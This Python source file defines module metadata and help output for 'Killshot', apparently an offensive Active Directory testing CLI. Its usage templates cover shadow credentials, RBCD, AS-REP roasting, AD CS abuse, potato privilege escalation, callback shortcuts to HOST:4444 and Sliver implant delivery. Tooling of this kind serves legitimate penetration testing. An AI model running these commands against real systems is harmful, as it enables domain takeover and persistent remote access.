#!/usr/bin/env python3
"""Module metadata and hierarchical help for Killshot's protocol CLI."""

from __future__ import annotations

from dataclasses import dataclass

from killshot import POTATOES, TOOLS
from killshot_module_specs import TOOL_MODULE_SPECS


@dataclass(frozen=True)
class ModuleHelp:
    name: str
    description: str
    actions: str
    usage: str
    remote_execute: bool = False
    tool_name: str = ""


MODULES: dict[str, ModuleHelp] = {
    "inventory": ModuleHelp(
        "inventory", "Read-only host identity, OS, network, and privilege inventory.",
        "execute",
        "killshot <ssh|winrm|smb> <target> -u USER -p PASS -M inventory execute",
        remote_execute=True,
    ),
    "smb-shares": ModuleHelp(
        "smb-shares", "Enumerate SMB shares through Killshot's authenticated NetExec transport.",
        "execute",
        "killshot smb TARGET -u USER -p PASS [-d DOMAIN] -M smb-shares execute",
        remote_execute=True,
    ),
    "smb-sessions": ModuleHelp(
        "smb-sessions", "Enumerate visible SMB and logged-on user sessions through Killshot.",
        "execute",
        "killshot smb TARGET -u USER [-p PASS|-k] [-d DOMAIN] -M smb-sessions execute",
        remote_execute=True,
    ),
    "smb-spider": ModuleHelp(
        "smb-spider", "Recursively list an accessible SMB share through Killshot.",
        "execute",
        "killshot smb TARGET -u USER -p PASS [-d DOMAIN] -M smb-spider execute --set share=NAME [--set depth=5]",
        remote_execute=True,
    ),
    "smb-dir": ModuleHelp(
        "smb-dir", "List a directory in an accessible SMB share through Killshot.",
        "execute",
        "killshot smb TARGET -u USER -p PASS [-d DOMAIN] -M smb-dir execute --set share=NAME [--set folder=PATH]",
        remote_execute=True,
    ),
    "smb-get": ModuleHelp(
        "smb-get", "Download one authorized lab file from an SMB share through Killshot.",
        "execute",
        "killshot smb TARGET -u USER -p PASS [-d DOMAIN] -M smb-get execute --set share=NAME --set remote=PATH --set local=PATH",
        remote_execute=True,
    ),
    "smb-script-canary": ModuleHelp(
        "smb-script-canary", "Generate and upload a uniquely named benign HTTP callback shell-script canary.",
        "execute",
        "killshot smb TARGET -u USER -p PASS -d DOMAIN -M smb-script-canary --set share=NAME --set url=http://HOST/file [--set name=canary.sh]",
        remote_execute=True,
    ),
    "smb-callback-lnk": ModuleHelp(
        "smb-callback-lnk", "Upload a benign one-shot TCP callback shortcut to an authorized writable SMB share.",
        "execute",
        "killshot smb TARGET -u USER -p PASS [-d DOMAIN] -M smb-callback-lnk execute --set share=NAME (--set callback=HOST [--set port=4444] | --set url=http://HOST/file) [--set name=callback-canary]",
        remote_execute=True,
    ),
    "smb-put": ModuleHelp(
        "smb-put", "Upload one authorized lab file to a writable SMB share through Killshot.",
        "execute",
        "killshot smb TARGET -u USER -p PASS [-d DOMAIN] -M smb-put execute --set share=NAME --set local=PATH --set remote=PATH",
        remote_execute=True,
    ),
    "smb-delete": ModuleHelp(
        "smb-delete", "Delete one explicitly named file from an authorized writable SMB share.",
        "execute",
        "killshot smb TARGET -u USER [-p PASS|-k] [-d DOMAIN] -M smb-delete execute --set share=NAME --set remote=PATH [--set kdc=HOST]",
        remote_execute=True,
    ),
    "rdp-shell": ModuleHelp(
        "rdp-shell", "Launch an authorized RDP alternate shell through Killshot/FreeRDP.",
        "execute",
        "killshot smb TARGET -u USER [-p PASS|-k] [-d DOMAIN] -M rdp-shell execute [--set endpoint=HOST:PORT] [--set drive=PATH] [--set auth_only=true]",
        remote_execute=True,
    ),
    "rdp-exec": ModuleHelp(
        "rdp-exec", "Launch a specified authorized command as an RDP alternate shell.",
        "execute",
        "killshot smb TARGET -u USER -p PASS --local-auth -M rdp-exec execute --set command='powershell.exe -File C:\\Tools\\collect.ps1' [--set drive=PATH]",
        remote_execute=True,
    ),
    "ldap-users": ModuleHelp(
        "ldap-users", "Enumerate domain users through Killshot's authenticated LDAP transport.",
        "execute",
        "killshot smb DC -u USER -p PASS [-d DOMAIN] -M ldap-users execute",
        remote_execute=True,
    ),
    "ldap-module": ModuleHelp(
        "ldap-module", "Run a named low-privilege NetExec LDAP module through Killshot.",
        "execute",
        "killshot smb DC -u USER -p PASS [-d DOMAIN] -M ldap-module execute --set name=whoami [--set options='KEY=value']",
        remote_execute=True,
    ),
    "bloodhound-collect": ModuleHelp(
        "bloodhound-collect", "Collect AD graph data client-side through Killshot/BloodHound.py.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M bloodhound-collect execute --set dc=FQDN --set out=DIR",
        remote_execute=True,
    ),
    "ad-writable": ModuleHelp(
        "ad-writable", "Enumerate writable AD objects through Killshot/BloodyAD.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-writable execute",
        remote_execute=True,
    ),
    "ad-profile": ModuleHelp(
        "ad-profile", "One-shot comprehensive read-only AD object profile through Killshot/BloodyAD.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-profile --set target=NAME [--set host=DC_FQDN --set kdc=IP]",
        remote_execute=True,
    ),
    "ad-trusts": ModuleHelp(
        "ad-trusts", "Discover and profile all trusted-domain objects in the current AD domain.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-trusts",
        remote_execute=True,
    ),
    "ad-object": ModuleHelp(
        "ad-object", "Read, set, or delete selected AD object attributes through Killshot/BloodyAD.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-object execute --set target=NAME [--set mode=read|set|delete --set attrs=ATTRS --set attr=ATTR --set value=VALUE]",
        remote_execute=True,
    ),
    "ad-rbcd": ModuleHelp(
        "ad-rbcd", "Add or remove an authorized RBCD delegation through Killshot/BloodyAD.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-rbcd execute --set mode=add|remove --set target=COMPUTER --set service=ACCOUNT",
        remote_execute=True,
    ),
    "ad-shadow": ModuleHelp(
        "ad-shadow", "Add a shadow credential to an authorized AD object through Killshot/BloodyAD.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-shadow execute --set target=ACCOUNT --set out=DIR",
        remote_execute=True,
    ),
    "ad-badsuccessor": ModuleHelp(
        "ad-badsuccessor", "Create an authorized dMSA successor in a delegated OU.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M ad-badsuccessor execute --set dmsa=NAME --set target=DN --set ou=OU_DN",
        remote_execute=True,
    ),
    "kerberos-s4u": ModuleHelp(
        "kerberos-s4u", "Request an S4U service ticket through Killshot/Impacket.",
        "execute",
        "killshot smb DC -u SERVICE -p PASS -d DOMAIN -M kerberos-s4u execute --set spn=SPN --set impersonate=USER --set out=DIR",
        remote_execute=True,
    ),
    "kerberos-asrep": ModuleHelp(
        "kerberos-asrep", "Request AS-REP roast material through Killshot/Impacket.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M kerberos-asrep execute --set users=FILE --set out=FILE",
        remote_execute=True,
    ),
    "smb-tasklist": ModuleHelp(
        "smb-tasklist", "Enumerate remote processes through authenticated SMB RPC.",
        "execute",
        "killshot smb TARGET -u USER -p PASS -M smb-tasklist execute [--set filter=NAME]",
        remote_execute=True,
    ),
    "mssql-query": ModuleHelp(
        "mssql-query", "Run an authorized SQL query through Killshot's authenticated MSSQL transport.",
        "execute",
        "killshot mssql TARGET -u USER -p PASS [-d DOMAIN] -M mssql-query execute --set query='SELECT @@VERSION'",
        remote_execute=True,
    ),
    "adcs-request": ModuleHelp(
        "adcs-request", "Request an AD CS certificate through Killshot/Certipy.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M adcs-request execute --set ca=CA --set ca_host=HOST --set ca_ip=IP --set template=TEMPLATE --set upn=UPN --set out=FILE",
        remote_execute=True,
    ),
    "adcs-auth": ModuleHelp(
        "adcs-auth", "Authenticate an AD CS PFX through Killshot/Certipy.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M adcs-auth execute --set pfx=FILE",
        remote_execute=True,
    ),
    "adcs-template": ModuleHelp(
        "adcs-template", "Back up, configure, or restore an AD CS template through Killshot/Certipy.",
        "execute",
        "killshot smb DC -u USER -p PASS -d DOMAIN -M adcs-template execute --set template=NAME --set mode=save|write-default|restore --set file=PATH",
        remote_execute=True,
    ),
    "canary": ModuleHelp(
        "canary", "Benign transfer/execution canary with a unique verification token.",
        "generate, execute",
        "killshot <ssh|winrm|smb> <target> -u USER -p PASS -M canary [generate|execute] [--set callback=IP --set port=PORT]",
        remote_execute=True,
    ),
    "sliver": ModuleHelp(
        "sliver", "Generate/cache a Sliver mTLS implant and optionally deliver it.",
        "generate, execute",
        "killshot <ssh|winrm|smb> <target> -u USER -p PASS -M sliver [generate|execute] [--lhost IP] [--lport 443]",
        remote_execute=True,
    ),
    "lab-setup": ModuleHelp(
        "lab-setup", "Configure an intentionally vulnerable Windows credential/WinRM lab fixture (WinRM exposed to the lab network).",
        "execute",
        "killshot ssh TARGET -u ADMIN -p PASS -M lab-setup execute "
        "[--set user=NAME] [--set user_password=PASS] [--set admin=NAME] "
        "[--set admin_password=PASS] [--set service=NAME] "
        "[--set service_password=PASS] [--set reboot=true] --confirm-sensitive lab-setup",
        remote_execute=True,
    ),
}

for tool_name, info in TOOLS.items():
    module_name = tool_name.lower()
    policy = "generate, execute"
    usage = (
        f"killshot <ssh|winrm|smb> <target> -u USER -p PASS -M {module_name} "
        "[generate|execute] [--set NAME=VALUE] [--tool-args 'ARGS']"
    )
    MODULES[module_name] = ModuleHelp(
        module_name, str(info["desc"]), policy, usage,
        remote_execute=True, tool_name=tool_name,
    )

for tool_name, info in POTATOES.items():
    module_name = tool_name.lower()
    MODULES[module_name] = ModuleHelp(
        module_name, f"{info['desc']} (requires {info['requires']})",
        "generate, execute",
        f"killshot <ssh|winrm|smb> <target> -u USER -p PASS -M {module_name} "
        "[generate|execute] --set command='COMMAND' --confirm-sensitive " + module_name,
        remote_execute=True, tool_name=tool_name,
    )


def module_list(passthrough: dict | None = None) -> str:
    rows = ["Killshot modules", "", f"  {'Name':<24} {'Actions':<20} Description", "  " + "-" * 96]
    for module in MODULES.values():
        rows.append(f"  {module.name:<24} {module.actions:<20} {module.description}")
    if passthrough:
        rows += ["", "Installed NetExec-compatible passthrough modules"]
        for name, info in sorted(passthrough.items()):
            rows.append(f"  {name:<24} {'execute':<20} {info.description}")
    rows += ["", "Use: killshot -M <module> help", "     killshot <protocol> TARGET -u USER -M <module> --options"]
    return "\n".join(rows)


def _builtin_protocols(module: ModuleHelp) -> str:
    usage = module.usage.lower()
    protocols = [name for name in ("smb", "winrm", "ssh", "mssql") if name in usage]
    return ", ".join(protocols) or "smb, winrm, ssh"


def module_help(name: str, passthrough: dict | None = None) -> str:
    """Render consistent NXC-style offline help for built-ins and discovered modules."""
    key = name.lower()
    module = MODULES.get(key)
    if module:
        option_rows: list[str] = []
        spec = TOOL_MODULE_SPECS.get(module.name)
        if module.name == "lab-setup":
            option_rows.extend((
                "  user             optional  Lab username (default: ks_labuser)",
                "  user_password    optional  Lab user password",
                "  admin            optional  Lab administrator name (default: ks_labadmin)",
                "  admin_password   optional  Lab administrator password",
                "  service          optional  Lab service account (default: ks_service)",
                "  service_password optional  Lab service account password",
                "  reboot           optional  Reboot after setup (default: true)",
            ))
        if spec:
            for variable in spec.variables.values():
                requirement = "required" if variable.required else f"optional (default: {variable.default!r})"
                option_rows.append(f"  {variable.name:<16} {requirement:<28} {variable.description}")
        if not option_rows:
            option_rows.append("  None. This module has no module-specific options.")
        notes = []
        if spec and spec.detached:
            notes.append("Execution is detached; session/result verification remains required.")
        if spec and spec.sensitive:
            notes.append(f"Add --confirm-sensitive {module.name} for execution.")
        usage = module.usage
        example = usage.replace("<ssh|winrm|smb>", "smb").replace("<target>", "TARGET")
        return (
            f"Module: {module.name}\n"
            f"Synopsis: {module.description}\n"
            f"Usage: {usage}\n"
            f"Supported Protocols: {_builtin_protocols(module)}\n"
            f"Actions: {module.actions}\n"
            "Module Options:\n" + "\n".join(option_rows) + "\n"
            f"Examples:\n  {example}" + (("\n  " + " ".join(notes)) if notes else "")
        )

    passthrough = passthrough or {}
    info = passthrough.get(key) or next(
        (candidate for module_name, candidate in passthrough.items() if module_name.lower() == key),
        None,
    )
    if info is None:
        raise KeyError(name)
    protocols = ", ".join(info.supported_protocols)
    protocol = info.supported_protocols[0].lower() if info.supported_protocols else "smb"
    usage = f"killshot {protocol} TARGET -u USER [-p PASS|-H NTLM_HASH|-k] -M {info.name} [-o NAME=VALUE ...]"
    options = info.options_help.strip() or "  None declared by the installed module."
    return (
        f"Module: {info.name}\n"
        f"Synopsis: {info.description}\n"
        f"Usage: {usage}\n"
        f"Supported Protocols: {protocols}\n"
        "Actions: execute\n"
        f"Module Options:\n{options}\n"
        f"Examples:\n  killshot {protocol} TARGET -u USER -p '[REDACTED]' -M {info.name}"
    )
